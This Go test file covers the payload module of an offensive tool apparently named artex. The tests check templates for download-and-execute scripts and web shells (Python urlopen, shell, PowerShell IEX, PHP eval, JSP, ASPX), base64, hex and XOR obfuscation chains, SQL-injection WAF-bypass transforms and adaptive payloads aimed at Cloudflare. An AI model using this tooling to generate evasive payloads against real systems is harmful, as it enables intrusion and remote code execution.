package payload

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/config"
)

func TestEveryTemplateBuildsAndHashes(t *testing.T) {
	for _, tpl := range Templates() {
		params := map[string]string{}
		for _, p := range tpl.Params {
			switch p {
			case "url":
				params[p] = "https://example.com/stage.txt"
			default:
				params[p] = "cmd"
			}
		}
		res, err := Build(BuildInput{Template: tpl.ID, Params: params})
		if err != nil {
			t.Fatalf("%s: %v", tpl.ID, err)
		}
		if len(res.SHA256) != 64 || res.Size != len(res.Source) {
			t.Fatalf("%s: bad hash/size", tpl.ID)
		}
		if !res.Scan.Clean {
			t.Fatalf("%s: 生成物包含 high 级自检问题: %+v", tpl.ID, res.Scan.Findings)
		}
	}
}

func TestBase64EncoderIsReversibleForPython(t *testing.T) {
	res, err := Build(BuildInput{Template: "py-exec", Params: map[string]string{"url": "https://example.com/a"},
		Encoders: []string{"base64"}})
	if err != nil {
		t.Fatal(err)
	}
	idx := strings.Index(res.Source, "b64decode('")
	if idx < 0 {
		t.Fatalf("no base64 decoder: %s", res.Source)
	}
	rest := res.Source[idx+len("b64decode('"):]
	end := strings.Index(rest, "'")
	plain, err := base64.StdEncoding.DecodeString(rest[:end])
	if err != nil || !strings.Contains(string(plain), "urlopen") {
		t.Fatalf("decode: %v %q", err, plain)
	}
}

func TestHexAndXorDecoders(t *testing.T) {
	hexRes, err := Build(BuildInput{Template: "py-exec", Params: map[string]string{"url": "https://example.com/a"},
		Encoders: []string{"hex"}})
	if err != nil {
		t.Fatal(err)
	}
	idx := strings.Index(hexRes.Source, "unhexlify('")
	rest := hexRes.Source[idx+len("unhexlify('"):]
	end := strings.Index(rest, "'")
	raw, err := hex.DecodeString(rest[:end])
	if err != nil || !strings.Contains(string(raw), "urlopen") {
		t.Fatalf("hex decode: %v", err)
	}

	xorRes, err := Build(BuildInput{Template: "py-exec", Params: map[string]string{"url": "https://example.com/a"},
		Encoders: []string{"xor:k3y"}})
	if err != nil {
		t.Fatal(err)
	}
	idx = strings.Index(xorRes.Source, "unhexlify('")
	rest = xorRes.Source[idx+len("unhexlify('"):]
	end = strings.Index(rest, "'")
	enc, _ := hex.DecodeString(rest[:end])
	key := []byte("k3y")
	plain := make([]byte, len(enc))
	for i, b := range enc {
		plain[i] = b ^ key[i%len(key)]
	}
	if !strings.Contains(string(plain), "urlopen") {
		t.Fatalf("xor decode mismatch")
	}
}

func TestRejectsUnknownTemplateAndExcessEncoderChain(t *testing.T) {
	if _, err := Build(BuildInput{Template: "nope"}); err == nil {
		t.Fatal("unknown template accepted")
	}
	// Unbounded multi-layer encoder chains (e.g. 5 layers) and jsp/aspx decoders are supported in N4.
	if out, err := Build(BuildInput{Template: "php-eval", Params: map[string]string{"param": "c"},
		Encoders: []string{"base64", "hex"}}); err != nil || out.Source == "" {
		t.Fatalf("2-layer encoder chain should succeed, got err=%v", err)
	}
	if out5, err := Build(BuildInput{Template: "php-eval", Params: map[string]string{"param": "c"},
		Encoders: []string{"base64", "hex", "xor:k", "base64", "hex"}}); err != nil || len(out5.Encoders) != 5 {
		t.Fatalf("5-layer encoder chain should succeed in N4, got err=%v len=%d", err, len(out5.Encoders))
	}
	for _, tc := range []struct {
		tpl   string
		param string
	}{
		{"jsp-runtime", "cmd"},
		{"aspx-process", "cmd"},
	} {
		if out, err := Build(BuildInput{
			Template: tc.tpl,
			Params:   map[string]string{"param": tc.param},
			Encoders: []string{"base64"},
		}); err != nil || out.Source == "" {
			t.Fatalf("%s base64 wrapper should succeed in N4, got err=%v", tc.tpl, err)
		}
	}
	cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
		VulnClass: "sqli",
		WAFVendor: "cloudflare",
		StackHint: "postgres",
		Nonce:     "t99",
	})
	if len(cands) < 3 {
		t.Fatalf("expected adaptive synthesized candidates, got %d", len(cands))
	}
}

func TestScanFlagsPlatformMarkersAndKeys(t *testing.T) {
	res := Scan("// pojun\n-----BEGIN PRIVATE KEY-----\n")
	if res.Clean {
		t.Fatal("platform marker/private key must fail self-check")
	}
	if len(res.Findings) < 2 {
		t.Fatalf("findings: %+v", res.Findings)
	}
	if resArtex := Scan("// artex-marker\n"); resArtex.Clean {
		t.Fatal("artex platform marker must fail self-check")
	}
}

// 回归（v0.10.1）：编码链必须同时扫明文，否则 base64/hex 会把平台标识与私钥藏过去。
func TestEncodedPayloadStillScansPlaintext(t *testing.T) {
	for _, enc := range []string{"base64", "hex"} {
		res, err := Build(BuildInput{Template: "sh-exec",
			Params:   map[string]string{"url": "http://example.com/pojun.sh"},
			Encoders: []string{enc}})
		if err != nil {
			t.Fatalf("%s: %v", enc, err)
		}
		if res.Scan.Clean {
			t.Fatalf("%s: 编码后 high 级平台标识未被拦截", enc)
		}
		found := false
		for _, f := range res.Scan.Findings {
			if f.Rule == "platform-marker" && f.Level == "high" {
				found = true
			}
		}
		if !found {
			t.Fatalf("%s: 缺少 platform-marker 命中: %+v", enc, res.Scan.Findings)
		}
	}
}

// 扫描接口必须解开一层 base64/hex 再扫：A6 实测 base64("pojun") 曾被判 clean。
func TestScanDecodesEncodedPlatformMarker(t *testing.T) {
	for _, src := range []string{
		base64.StdEncoding.EncodeToString([]byte("pojun")),
		hex.EncodeToString([]byte("pojun")),
		base64.StdEncoding.EncodeToString([]byte("artex")),
		hex.EncodeToString([]byte("artex")),
	} {
		res := Scan(src)
		if res.Clean {
			t.Errorf("encoded platform marker %q must not be clean: %+v", src, res)
		}
	}
}

func TestBypassMaxLayersConfigEnforcement(t *testing.T) {
	orig := config.Snapshot().Config.Payload.BypassMaxLayers
	t.Cleanup(func() {
		config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
			s.Config.Payload.BypassMaxLayers = orig
		})
	})

	config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
		s.Config.Payload.BypassMaxLayers = 2
	})
	if out, err := Build(BuildInput{
		Template: "php-eval",
		Params:   map[string]string{"param": "c"},
		Encoders: []string{"base64", "hex"},
	}); err != nil || len(out.Encoders) != 2 {
		t.Fatalf("2 layers within BypassMaxLayers=2 should succeed, got err=%v", err)
	}
	if _, err := Build(BuildInput{
		Template: "php-eval",
		Params:   map[string]string{"param": "c"},
		Encoders: []string{"base64", "hex", "url"},
	}); err == nil {
		t.Fatal("expected 3 layers to be rejected when BypassMaxLayers=2")
	}
}

func TestWrapDecodeEscapesXORKeyAndFixesURLEncoderAndWrappers(t *testing.T) {
	weirdKey := "k'3\\y$\"\n"
	for _, tc := range []struct {
		tpl   string
		param string
	}{
		{"php-eval", "cmd"},
		{"py-exec", "https://example.com/a"},
		{"ps1-iex", "https://example.com/a"},
		{"sh-exec", "https://example.com/a"},
		{"node-eval", "cmd"},
		{"jsp-runtime", "cmd"},
		{"aspx-process", "cmd"},
		{"go-exec", "cmd"},
	} {
		pName := "param"
		if strings.HasPrefix(tc.param, "http") {
			pName = "url"
		}
		res, err := Build(BuildInput{
			Template: tc.tpl,
			Params:   map[string]string{pName: tc.param},
			Encoders: []string{"xor:" + weirdKey, "url", "hex", "base64"},
		})
		if err != nil {
			t.Fatalf("%s multi-stage build failed: %v", tc.tpl, err)
		}
		if strings.Contains(res.Source, weirdKey) {
			t.Fatalf("%s leaked raw unescaped xor key into wrapper: %s", tc.tpl, res.Source)
		}
		if len(res.Encoders) != 4 {
			t.Fatalf("%s expected 4 encoders, got %v", tc.tpl, res.Encoders)
		}
	}

	// Verify RFC3986 percent encoding in "url" encoder and JSP URLDecoder/URLEncoder + response.getWriter()
	jspURL, err := Build(BuildInput{
		Template: "jsp-runtime",
		Params:   map[string]string{"param": "c+1"},
		Encoders: []string{"url"},
	})
	if err != nil {
		t.Fatalf("jsp url build failed: %v", err)
	}
	if strings.Contains(jspURL.Source, "out.print") {
		t.Fatalf("jsp url wrapper must not use raw out.print: %s", jspURL.Source)
	}
	if !strings.Contains(jspURL.Source, "URLDecoder.decode") || !strings.Contains(jspURL.Source, "URLEncoder.encode") || !strings.Contains(jspURL.Source, "response.getWriter().print") {
		t.Fatalf("jsp url wrapper missing URLDecoder/URLEncoder/getWriter: %s", jspURL.Source)
	}
	if !strings.Contains(jspURL.Source, "%2B") || !strings.Contains(jspURL.Source, "%22") {
		t.Fatalf("expected RFC3986 encoded %%2B and %%22 in jsp url output: %s", jspURL.Source)
	}
}

func TestTransformWebPayloadParameterizedDefaultsAndSuffixArgs(t *testing.T) {
	// Explicit suffix args
	if got := TransformWebPayload("SELECT 1", "sql_versioned:80000"); got != "/*!80000SELECT*//**/1" {
		t.Fatalf("unexpected sql_versioned:80000 output: %q", got)
	}
	if got := TransformWebPayload("x", "multipart_safe_pad:5"); got != "     x" {
		t.Fatalf("unexpected multipart_safe_pad:5 output: %q", got)
	}
	if got := TransformWebPayload("hi", "oversize_json_pad:10"); got != `{"_pad":"aaaaaaaaaa","q":"hi"}` {
		t.Fatalf("unexpected oversize_json_pad:10 output: %q", got)
	}

	// Config-backed defaults when no suffix arg is passed
	orig := config.Snapshot().Config.Payload
	t.Cleanup(func() {
		config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
			s.Config.Payload = orig
		})
	})
	config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
		s.Config.Payload.OversizeJSONPadBytes = 12
		s.Config.Payload.MultipartSafePadBytes = 4
		s.Config.Payload.SQLVersionedComment = "50001"
	})
	if got := TransformWebPayload("UNION 1", "sql_versioned"); got != "/*!50001UNION*//**/1" {
		t.Fatalf("expected config SQLVersionedComment 50001, got %q", got)
	}
	if got := TransformWebPayload("x", "multipart_safe_pad"); got != "    x" {
		t.Fatalf("expected config MultipartSafePadBytes=4, got %q", got)
	}
	if got := TransformWebPayload("hi", "oversize_json_pad"); got != `{"_pad":"aaaaaaaaaaaa","q":"hi"}` {
		t.Fatalf("expected config OversizeJSONPadBytes=12, got %q", got)
	}
}
